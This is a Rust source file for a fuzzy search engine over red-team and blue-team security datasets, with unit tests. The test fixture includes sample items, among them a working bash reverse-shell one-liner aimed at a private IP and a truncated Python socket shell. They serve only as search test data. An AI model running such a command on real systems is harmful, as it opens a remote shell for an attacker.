use crate::models::{
    Category, DatasetItemsResponse, DatasetSource, DatasetSummary, HighlightedField, ItemHit,
    MetaResponse, RawDatasetsFile, RawSourceInfo, SearchResponse, SourceRecordOut, SourcesResponse,
};
use nucleo_matcher::pattern::{CaseMatching, Normalization, Pattern};
use nucleo_matcher::{Config, Matcher, Utf32String};
use rayon::prelude::*;
use std::collections::HashMap;
use std::ops::Range;
use std::path::Path;
use std::time::Instant;

pub const MAX_QUERY_LEN: usize = 200;
pub const MAX_LIMIT: usize = 100;
pub const DEFAULT_LIMIT: usize = 30;

#[derive(Debug)]
struct DatasetRecord {
    id: String,
    name: String,
    path: String,
    category: Category,
    description: String,
    item_count: usize,
    source: DatasetSource,
    item_range: Range<usize>,
    name_utf32: Utf32String,
    desc_utf32: Utf32String,
    combined_utf32: Utf32String,
}

#[derive(Debug)]
struct ItemRecord {
    dataset_idx: usize,
    category: Category,
    title: String,
    fields: Vec<(String, String)>,
    body: Option<String>,
    title_utf32: Utf32String,
    full_utf32: Utf32String,
}

pub struct SearchEngine {
    generated_at: String,
    categories: Vec<String>,
    category_labels: HashMap<String, String>,
    datasets: Vec<DatasetRecord>,
    dataset_by_id: HashMap<String, usize>,
    items: Vec<ItemRecord>,
}

impl SearchEngine {
    pub fn from_files(
        datasets_path: &Path,
        sources_path: Option<&Path>,
        gitmodules_path: Option<&Path>,
    ) -> Result<Self, String> {
        let raw_json = std::fs::read_to_string(datasets_path)
            .map_err(|e| format!("Failed to read {}: {e}", datasets_path.display()))?;
        let raw: RawDatasetsFile = serde_json::from_str(&raw_json)
            .map_err(|e| format!("Failed to parse {}: {e}", datasets_path.display()))?;

        let mut sources_map: HashMap<String, RawSourceInfo> = HashMap::new();
        if let Some(sp) = sources_path {
            if sp.is_file() {
                if let Ok(s_txt) = std::fs::read_to_string(sp) {
                    if let Ok(parsed) = serde_json::from_str::<HashMap<String, RawSourceInfo>>(&s_txt) {
                        sources_map = parsed;
                    }
                }
            }
        }

        let gm_urls = gitmodules_path
            .filter(|p| p.is_file())
            .and_then(|p| std::fs::read_to_string(p).ok())
            .map(|txt| parse_gitmodules(&txt))
            .unwrap_or_default();

        Ok(Self::from_raw(raw, sources_map, gm_urls))
    }

    pub fn from_raw(
        raw: RawDatasetsFile,
        sources_map: HashMap<String, RawSourceInfo>,
        gm_urls: HashMap<String, String>,
    ) -> Self {
        let mut datasets = Vec::with_capacity(raw.datasets.len());
        let mut dataset_by_id = HashMap::with_capacity(raw.datasets.len());
        let total_items_est: usize = raw.datasets.iter().map(|d| d.items.len()).sum();
        let mut items = Vec::with_capacity(total_items_est);

        for raw_ds in raw.datasets {
            let ds_idx = datasets.len();
            let category = Category::from_str_opt(&raw_ds.category).unwrap_or(Category::General);

            let source = resolve_source(&raw_ds.id, &raw_ds.name, &raw_ds.path, &sources_map, &gm_urls);

            let start = items.len();
            for raw_item in raw_ds.items {
                let fields: Vec<(String, String)> = raw_item
                    .f
                    .unwrap_or_default()
                    .into_iter()
                    .map(|(k, v)| (json_val_to_string(&k), json_val_to_string(&v)))
                    .collect();

                let mut full_text = String::with_capacity(raw_item.t.len() + 256);
                full_text.push_str(&raw_item.t);
                for (k, v) in &fields {
                    full_text.push(' ');
                    full_text.push_str(k);
                    full_text.push(' ');
                    full_text.push_str(v);
                }
                if let Some(ref b) = raw_item.b {
                    full_text.push(' ');
                    full_text.push_str(b);
                }

                let title_utf32 = Utf32String::from(raw_item.t.as_str());
                let full_utf32 = Utf32String::from(full_text.as_str());

                items.push(ItemRecord {
                    dataset_idx: ds_idx,
                    category,
                    title: raw_item.t,
                    fields,
                    body: raw_item.b,
                    title_utf32,
                    full_utf32,
                });
            }
            let end = items.len();

            let combined = format!("{} {}", raw_ds.name, raw_ds.description);
            let name_utf32 = Utf32String::from(raw_ds.name.as_str());
            let desc_utf32 = Utf32String::from(raw_ds.description.as_str());
            let combined_utf32 = Utf32String::from(combined.as_str());

            dataset_by_id.insert(raw_ds.id.clone(), ds_idx);
            datasets.push(DatasetRecord {
                id: raw_ds.id,
                name: raw_ds.name,
                path: raw_ds.path,
                category,
                description: raw_ds.description,
                item_count: if raw_ds.item_count > 0 {
                    raw_ds.item_count
                } else {
                    end - start
                },
                source,
                item_range: start..end,
                name_utf32,
                desc_utf32,
                combined_utf32,
            });
        }

        let categories = if raw.categories.is_empty() {
            vec![
                "red_team".to_string(),
                "blue_team".to_string(),
                "general".to_string(),
            ]
        } else {
            raw.categories
        };

        let mut category_labels = raw.category_labels;
        category_labels
            .entry("red_team".to_string())
            .or_insert_with(|| "Red Team".to_string());
        category_labels
            .entry("blue_team".to_string())
            .or_insert_with(|| "Blue Team".to_string());
        category_labels
            .entry("general".to_string())
            .or_insert_with(|| "General Computer Knowledge".to_string());

        Self {
            generated_at: raw.generated_at,
            categories,
            category_labels,
            datasets,
            dataset_by_id,
            items,
        }
    }

    pub fn dataset_count(&self) -> usize {
        self.datasets.len()
    }

    pub fn item_count(&self) -> usize {
        self.items.len()
    }

    pub fn meta(&self) -> MetaResponse {
        let verified_sources = self.datasets.iter().filter(|d| d.source.verified).count();
        let datasets = self
            .datasets
            .iter()
            .map(|d| d.to_summary(Vec::new(), Vec::new()))
            .collect();
        MetaResponse {
            generated_at: self.generated_at.clone(),
            categories: self.categories.clone(),
            category_labels: self.category_labels.clone(),
            total_datasets: self.datasets.len(),
            total_items: self.items.len(),
            verified_sources,
            datasets,
        }
    }

    pub fn sources(&self) -> SourcesResponse {
        let verified_count = self.datasets.iter().filter(|d| d.source.verified).count();
        let sources = self
            .datasets
            .iter()
            .map(|d| SourceRecordOut {
                id: d.id.clone(),
                name: d.name.clone(),
                category: d.category.as_str().to_string(),
                item_count: d.item_count,
                source: d.source.clone(),
            })
            .collect();
        SourcesResponse {
            total_datasets: self.datasets.len(),
            verified_count,
            sources,
        }
    }

    pub fn search_all(
        &self,
        raw_query: &str,
        category_str: &str,
        offset: usize,
        limit: usize,
    ) -> SearchResponse {
        let start = Instant::now();
        let query = sanitize_query(raw_query);
        let limit = limit.clamp(1, MAX_LIMIT);
        let cat_filter = Category::from_str_opt(category_str);
        let norm_cat = cat_filter.map(|c| c.as_str()).unwrap_or("all").to_string();

        if query.is_empty() {
            let datasets: Vec<DatasetSummary> = self
                .datasets
                .iter()
                .filter(|d| cat_filter.map_or(true, |c| d.category == c))
                .map(|d| d.to_summary(Vec::new(), Vec::new()))
                .collect();
            let total_datasets = datasets.len();
            return SearchResponse {
                query,
                category: norm_cat,
                took_ms: start.elapsed().as_secs_f64() * 1000.0,
                total_datasets,
                total_items: 0,
                offset,
                limit,
                has_more: false,
                datasets,
                items: Vec::new(),
            };
        }

        let pattern = Pattern::parse(&query, CaseMatching::Smart, Normalization::Smart);
        let mut matcher = Matcher::new(Config::DEFAULT);
        let mut indices = Vec::new();

        // 1. Score matching datasets
        let mut ds_hits: Vec<(usize, u32)> = self
            .datasets
            .iter()
            .enumerate()
            .filter(|(_, d)| cat_filter.map_or(true, |c| d.category == c))
            .filter_map(|(idx, d)| {
                let name_score = pattern.score(d.name_utf32.slice(..), &mut matcher);
                let combined_score = pattern.score(d.combined_utf32.slice(..), &mut matcher);
                match (name_score, combined_score) {
                    (Some(ns), Some(cs)) => Some((idx, ns.saturating_mul(2).max(cs))),
                    (Some(ns), None) => Some((idx, ns.saturating_mul(2))),
                    (None, Some(cs)) => Some((idx, cs)),
                    (None, None) => None,
                }
            })
            .collect();

        ds_hits.sort_unstable_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));

        let datasets: Vec<DatasetSummary> = ds_hits
            .into_iter()
            .map(|(idx, _)| {
                let d = &self.datasets[idx];
                indices.clear();
                pattern.indices(d.name_utf32.slice(..), &mut matcher, &mut indices);
                let name_hl = char_indices_to_utf16_ranges(&d.name, &indices);

                indices.clear();
                pattern.indices(d.desc_utf32.slice(..), &mut matcher, &mut indices);
                let desc_hl = char_indices_to_utf16_ranges(&d.description, &indices);

                d.to_summary(name_hl, desc_hl)
            })
            .collect();

        // 2. Parallel fuzzy search across all items using Rayon + thread-local Matcher
        let mut item_hits: Vec<(usize, u32)> = self
            .items
            .par_iter()
            .enumerate()
            .filter(|(_, it)| cat_filter.map_or(true, |c| it.category == c))
            .map_init(
                || Matcher::new(Config::DEFAULT),
                |m, (idx, it)| {
                    let full_score = pattern.score(it.full_utf32.slice(..), m)?;
                    let title_bonus = pattern
                        .score(it.title_utf32.slice(..), m)
                        .map(|s| s / 4)
                        .unwrap_or(0);
                    Some((idx, full_score.saturating_add(title_bonus)))
                },
            )
            .flatten()
            .collect();

        let total_items = item_hits.len();
        item_hits.sort_unstable_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));

        let page_end = offset.saturating_add(limit).min(total_items);
        let has_more = page_end < total_items;

        let items: Vec<ItemHit> = if offset < page_end {
            item_hits[offset..page_end]
                .iter()
                .map(|&(idx, score)| {
                    self.build_item_hit(&self.items[idx], score, Some(&pattern), &mut matcher, &mut indices)
                })
                .collect()
        } else {
            Vec::new()
        };

        SearchResponse {
            query,
            category: norm_cat,
            took_ms: start.elapsed().as_secs_f64() * 1000.0,
            total_datasets: datasets.len(),
            total_items,
            offset,
            limit,
            has_more,
            datasets,
            items,
        }
    }

    pub fn dataset_items(
        &self,
        dataset_id: &str,
        raw_query: &str,
        offset: usize,
        limit: usize,
    ) -> Option<DatasetItemsResponse> {
        let start = Instant::now();
        let ds_idx = *self.dataset_by_id.get(dataset_id)?;
        let ds = &self.datasets[ds_idx];
        let ds_items = &self.items[ds.item_range.clone()];

        let query = sanitize_query(raw_query);
        let limit = limit.clamp(1, MAX_LIMIT);
        let mut matcher = Matcher::new(Config::DEFAULT);
        let mut indices = Vec::new();

        if query.is_empty() {
            let total_items = ds_items.len();
            let page_end = offset.saturating_add(limit).min(total_items);
            let has_more = page_end < total_items;
            let items = if offset < page_end {
                ds_items[offset..page_end]
                    .iter()
                    .map(|it| self.build_item_hit(it, 0, None, &mut matcher, &mut indices))
                    .collect()
            } else {
                Vec::new()
            };

            return Some(DatasetItemsResponse {
                dataset: ds.to_summary(Vec::new(), Vec::new()),
                query,
                took_ms: start.elapsed().as_secs_f64() * 1000.0,
                total_items,
                offset,
                limit,
                has_more,
                items,
            });
        }

        let pattern = Pattern::parse(&query, CaseMatching::Smart, Normalization::Smart);
        let mut hits: Vec<(usize, u32)> = if ds_items.len() > 250 {
            ds_items
                .par_iter()
                .enumerate()
                .map_init(
                    || Matcher::new(Config::DEFAULT),
                    |m, (idx, it)| {
                        let s = pattern.score(it.full_utf32.slice(..), m)?;
                        Some((idx, s))
                    },
                )
                .flatten()
                .collect()
        } else {
            ds_items
                .iter()
                .enumerate()
                .filter_map(|(idx, it)| {
                    pattern.score(it.full_utf32.slice(..), &mut matcher).map(|s| (idx, s))
                })
                .collect()
        };

        let total_items = hits.len();
        hits.sort_unstable_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));

        let page_end = offset.saturating_add(limit).min(total_items);
        let has_more = page_end < total_items;
        let items = if offset < page_end {
            hits[offset..page_end]
                .iter()
                .map(|&(idx, score)| {
                    self.build_item_hit(&ds_items[idx], score, Some(&pattern), &mut matcher, &mut indices)
                })
                .collect()
        } else {
            Vec::new()
        };

        Some(DatasetItemsResponse {
            dataset: ds.to_summary(Vec::new(), Vec::new()),
            query,
            took_ms: start.elapsed().as_secs_f64() * 1000.0,
            total_items,
            offset,
            limit,
            has_more,
            items,
        })
    }

    fn build_item_hit(
        &self,
        it: &ItemRecord,
        score: u32,
        pattern: Option<&Pattern>,
        matcher: &mut Matcher,
        indices: &mut Vec<u32>,
    ) -> ItemHit {
        let ds = &self.datasets[it.dataset_idx];
        let title_highlights = if let Some(pat) = pattern {
            indices.clear();
            pat.indices(it.title_utf32.slice(..), matcher, indices);
            char_indices_to_utf16_ranges(&it.title, indices)
        } else {
            Vec::new()
        };

        let fields: Vec<HighlightedField> = it
            .fields
            .iter()
            .map(|(k, v)| {
                let (key_highlights, value_highlights) = if let Some(pat) = pattern {
                    indices.clear();
                    let ku = Utf32String::from(k.as_str());
                    pat.indices(ku.slice(..), matcher, indices);
                    let kh = char_indices_to_utf16_ranges(k, indices);

                    indices.clear();
                    let vu = Utf32String::from(v.as_str());
                    pat.indices(vu.slice(..), matcher, indices);
                    let vh = char_indices_to_utf16_ranges(v, indices);
                    (kh, vh)
                } else {
                    (Vec::new(), Vec::new())
                };
                HighlightedField {
                    key: k.clone(),
                    value: v.clone(),
                    key_highlights,
                    value_highlights,
                }
            })
            .collect();

        let body_highlights = match (&it.body, pattern) {
            (Some(b), Some(pat)) => {
                indices.clear();
                let bu = Utf32String::from(b.as_str());
                pat.indices(bu.slice(..), matcher, indices);
                char_indices_to_utf16_ranges(b, indices)
            }
            _ => Vec::new(),
        };

        ItemHit {
            dataset_id: ds.id.clone(),
            dataset_name: ds.name.clone(),
            category: ds.category.as_str().to_string(),
            title: it.title.clone(),
            title_highlights,
            fields,
            body: it.body.clone(),
            body_highlights,
            score,
        }
    }
}

impl DatasetRecord {
    fn to_summary(
        &self,
        name_highlights: Vec<[usize; 2]>,
        desc_highlights: Vec<[usize; 2]>,
    ) -> DatasetSummary {
        DatasetSummary {
            id: self.id.clone(),
            name: self.name.clone(),
            path: self.path.clone(),
            category: self.category.as_str().to_string(),
            description: self.description.clone(),
            item_count: self.item_count,
            source: self.source.clone(),
            name_highlights,
            desc_highlights,
        }
    }
}

pub fn sanitize_query(raw: &str) -> String {
    let trimmed = raw.trim();
    let mut out = String::with_capacity(trimmed.len().min(MAX_QUERY_LEN));
    for ch in trimmed.chars() {
        if !ch.is_control() {
            out.push(ch);
            if out.chars().count() >= MAX_QUERY_LEN {
                break;
            }
        }
    }
    out
}

/// Convert sorted/unsorted character indices from `nucleo_matcher` into merged
/// exclusive `[start, end)` UTF-16 code-unit ranges for safe `String.slice` in JS.
pub fn char_indices_to_utf16_ranges(text: &str, char_indices: &[u32]) -> Vec<[usize; 2]> {
    if char_indices.is_empty() || text.is_empty() {
        return Vec::new();
    }

    let mut sorted: Vec<usize> = char_indices.iter().map(|&i| i as usize).collect();
    sorted.sort_unstable();
    sorted.dedup();

    // Map each char index to its UTF-16 start and end offset.
    let mut utf16_offsets: Vec<(usize, usize)> = Vec::new();
    let mut utf16_pos = 0usize;
    let mut target_ptr = 0usize;

    for (char_idx, ch) in text.chars().enumerate() {
        let len16 = ch.len_utf16();
        while target_ptr < sorted.len() && sorted[target_ptr] < char_idx {
            target_ptr += 1;
        }
        if target_ptr < sorted.len() && sorted[target_ptr] == char_idx {
            utf16_offsets.push((utf16_pos, utf16_pos + len16));
            target_ptr += 1;
        }
        utf16_pos += len16;
        if target_ptr >= sorted.len() {
            break;
        }
    }

    let mut merged: Vec<[usize; 2]> = Vec::with_capacity(utf16_offsets.len());
    for (s, e) in utf16_offsets {
        if let Some(last) = merged.last_mut() {
            if s <= last[1] {
                if e > last[1] {
                    last[1] = e;
                }
                continue;
            }
        }
        merged.push([s, e]);
    }
    merged
}

fn json_val_to_string(v: &serde_json::Value) -> String {
    match v {
        serde_json::Value::String(s) => s.clone(),
        serde_json::Value::Null => String::new(),
        other => other.to_string(),
    }
}

fn parse_gitmodules(content: &str) -> HashMap<String, String> {
    let mut map = HashMap::new();
    let mut current_path: Option<String> = None;
    let mut current_url: Option<String> = None;

    for line in content.lines() {
        let t = line.trim();
        if t.starts_with("[submodule") {
            if let (Some(p), Some(u)) = (current_path.take(), current_url.take()) {
                map.insert(p, u);
            }
        } else if let Some(rest) = t.strip_prefix("path") {
            if let Some(val) = rest.trim_start().strip_prefix('=') {
                current_path = Some(val.trim().trim_matches('"').to_string());
            }
        } else if let Some(rest) = t.strip_prefix("url") {
            if let Some(val) = rest.trim_start().strip_prefix('=') {
                current_url = Some(val.trim().trim_matches('"').to_string());
            }
        }
    }
    if let (Some(p), Some(u)) = (current_path, current_url) {
        map.insert(p, u);
    }
    map
}

fn resolve_source(
    id: &str,
    name: &str,
    path: &str,
    sources_map: &HashMap<String, RawSourceInfo>,
    gm_urls: &HashMap<String, String>,
) -> DatasetSource {
    if let Some(info) = sources_map.get(id) {
        let safe_url = info
            .url
            .as_ref()
            .filter(|u| u.starts_with("https://huggingface.co/"))
            .cloned();
        let search_url = info
            .search_url
            .clone()
            .unwrap_or_else(|| format!("https://huggingface.co/datasets?search={name}"));
        return DatasetSource {
            verified: safe_url.is_some(),
            url: safe_url,
            search_url,
            author: info.author.clone(),
            license: info.license.clone(),
        };
    }

    let gm_url = gm_urls
        .get(path)
        .filter(|u| u.starts_with("https://huggingface.co/"))
        .cloned();
    let author = gm_url.as_ref().and_then(|u| {
        u.split("huggingface.co/datasets/")
            .nth(1)
            .and_then(|rest| rest.split('/').next())
            .map(|s| s.to_string())
    });

    DatasetSource {
        verified: gm_url.is_some(),
        url: gm_url,
        search_url: format!("https://huggingface.co/datasets?search={name}"),
        author,
        license: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{RawDataset, RawItem};

    fn sample_engine() -> SearchEngine {
        let raw = RawDatasetsFile {
            generated_at: "2026-12-30T00:00:00Z".into(),
            categories: vec!["red_team".into(), "blue_team".into(), "general".into()],
            category_labels: HashMap::new(),
            datasets: vec![
                RawDataset {
                    id: "reverse-shell".into(),
                    name: "Reverse_Shell_Payloads_Dataset".into(),
                    path: "Reverse_Shell_Payloads_Dataset".into(),
                    category: "red_team".into(),
                    description: "Bash, Python, and Netcat reverse shell one-liners".into(),
                    readme: None,
                    item_count: 2,
                    items: vec![
                        RawItem {
                            t: "Bash TCP Reverse Shell".into(),
                            f: Some(vec![
                                (serde_json::json!("lang"), serde_json::json!("bash")),
                                (serde_json::json!("payload"), serde_json::json!("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")),
                            ]),
                            b: None,
                        },
                        RawItem {
                            t: "Python3 Socket Shell".into(),
                            f: None,
                            b: Some("python3 -c 'import socket,subprocess,os...'".into()),
                        },
                    ],
                },
                RawDataset {
                    id: "ad-attacks-en".into(),
                    name: "ad-attacks-en".into(),
                    path: "ad-attacks-en".into(),
                    category: "blue_team".into(),
                    description: "Active Directory kerberoasting detection rules".into(),
                    readme: None,
                    item_count: 1,
                    items: vec![RawItem {
                        t: "Kerberoasting Detection".into(),
                        f: Some(vec![(serde_json::json!("mitre"), serde_json::json!("T1558.003"))]),
                        b: None,
                    }],
                },
            ],
        };

        let mut gm = HashMap::new();
        gm.insert(
            "ad-attacks-en".into(),
            "https://huggingface.co/datasets/AYI-NEDJIMI/ad-attacks-en".into(),
        );
        SearchEngine::from_raw(raw, HashMap::new(), gm)
    }

    #[test]
    fn test_char_indices_to_utf16_ranges_ascii_and_emoji() {
        // "w🎁h" -> 'w' is 1 utf16 unit (0..1), '🎁' is 2 utf16 units (1..3), 'h' is 1 utf16 unit (3..4)
        let text = "w🎁h";
        let ranges = char_indices_to_utf16_ranges(text, &[0, 2]);
        assert_eq!(ranges, vec![[0, 1], [3, 4]]);

        // Adjacent chars merge into a single range
        let ranges_adj = char_indices_to_utf16_ranges("hello", &[1, 2, 3]);
        assert_eq!(ranges_adj, vec![[1, 4]]);
    }

    #[test]
    fn test_fuzzy_search_and_category_filter() {
        let engine = sample_engine();
        let res = engine.search_all("bash revshell", "red_team", 0, 10);
        assert_eq!(res.total_items, 1);
        assert_eq!(res.items[0].title, "Bash TCP Reverse Shell");
        assert!(!res.items[0].title_highlights.is_empty());

        // Filtering by blue_team should exclude red_team items
        let res_blue = engine.search_all("bash", "blue_team", 0, 10);
        assert_eq!(res_blue.total_items, 0);
    }

    #[test]
    fn test_dataset_items_and_source_resolution() {
        let engine = sample_engine();
        let res = engine.dataset_items("ad-attacks-en", "T1558", 0, 10).unwrap();
        assert_eq!(res.total_items, 1);
        assert!(res.dataset.source.verified);
        assert_eq!(
            res.dataset.source.url.as_deref(),
            Some("https://huggingface.co/datasets/AYI-NEDJIMI/ad-attacks-en")
        );
        assert_eq!(res.dataset.source.author.as_deref(), Some("AYI-NEDJIMI"));
    }

    #[test]
    fn test_sanitize_query_strips_control_and_truncates() {
        let dirty = "  hello\x00world\n  ";
        assert_eq!(sanitize_query(dirty), "helloworld");

        let long = "a".repeat(500);
        assert_eq!(sanitize_query(&long).len(), MAX_QUERY_LEN);
    }
}
